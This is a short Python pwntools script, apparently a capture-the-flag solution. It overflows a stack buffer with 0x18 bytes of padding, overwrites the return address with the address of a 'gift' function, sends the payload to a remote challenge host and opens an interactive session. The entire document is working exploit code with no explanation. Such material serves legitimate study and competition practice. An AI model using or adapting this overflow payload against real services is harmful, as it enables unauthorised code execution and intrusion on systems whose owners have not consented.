from pwn import *
context(log_level = 'debug')

# gift	.text	00000000004005B6	00000020	00000008		R	.	.	.	.	.	B	.	.	.
payload = b'a' * (0x10 + 0x8) + p64(0x4005B6)

q = remote("node4.anna.nssnode.cn", 24814)
q.sendline(payload)
q.interactive()
